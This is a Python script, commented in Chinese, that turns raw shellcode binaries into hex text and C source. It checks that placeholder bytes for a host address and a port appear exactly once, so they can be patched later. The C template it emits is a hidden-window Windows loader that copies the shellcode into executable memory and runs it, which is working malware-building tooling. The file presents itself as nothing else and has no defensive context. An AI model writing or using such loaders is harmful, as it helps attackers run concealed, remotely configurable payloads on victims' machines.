#!/usr/bin/env python3
"""从 raw shellcode .bin 生成 .raw.txt 与 .c 模板，并校验占位符唯一性。"""
import sys, os

PATS = [bytes([k]) * 4 for k in (1, 9, 3, 4, 5, 6, 7, 8)]
PORT = bytes([0xd9, 0x03])

C_TMPL = '''#include <iostream>
#include "stdio.h"
#include "Windows.h"
#pragma comment(linker,"/subsystem://"windows//" /entry://"mainCRTStartup//"")

unsigned char shellcode[] = "{data}";

void main()
{{
    LPVOID Memory = VirtualAlloc(NULL, sizeof(shellcode), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(Memory, shellcode, sizeof(shellcode));
    ((void(*)())Memory)();
}}
'''

def main():
    path = sys.argv[1]
    data = open(path, 'rb').read()
    ok = True
    for i, p in enumerate(PATS):
        n = data.count(p)
        if n != 1:
            print(f"ERROR {path}: host pattern #{i} ({p.hex()}) count={n}")
            ok = False
    n = data.count(PORT)
    if n != 1:
        # 注意：01 01 01 01 等模式包含 d9? no; PORT d9 03 可能偶然出现
        print(f"ERROR {path}: port placeholder d903 count={n}")
        ok = False
    if not ok:
        sys.exit(1)
    # .raw.txt
    raw = data.hex()
    for i, p in enumerate(PATS):
        hp = p.hex()
        if raw.count(hp) != 1:
            print(f"ERROR raw {path}: pattern {hp} count={raw.count(hp)}")
            sys.exit(1)
    if raw.count('d903') != 1:
        print(f"ERROR raw {path}: d903 count={raw.count('d903')}")
        sys.exit(1)
    base = path[:-4]
    open(base + '.raw.txt', 'w').write(raw)
    # .c
    esc = ''.join('\\x%02x' % b for b in data)
    for i, p in enumerate(PATS):
        ep = ''.join('\\x%02x' % b for b in p)
        if esc.count(ep) != 1:
            print(f"ERROR c {path}: pattern {ep} count={esc.count(ep)}")
            sys.exit(1)
    if esc.count('\\xd9\\x03') != 1:
        print(f"ERROR c {path}: port count={esc.count('\\xd9\\x03')}")
        sys.exit(1)
    open(base + '.c', 'w').write(C_TMPL.format(data=esc))
    print(f"{os.path.basename(base)}: bin={len(data)}B raw={len(raw)} c={os.path.getsize(base + '.c')}B placeholders=OK")

if __name__ == '__main__':
    main()
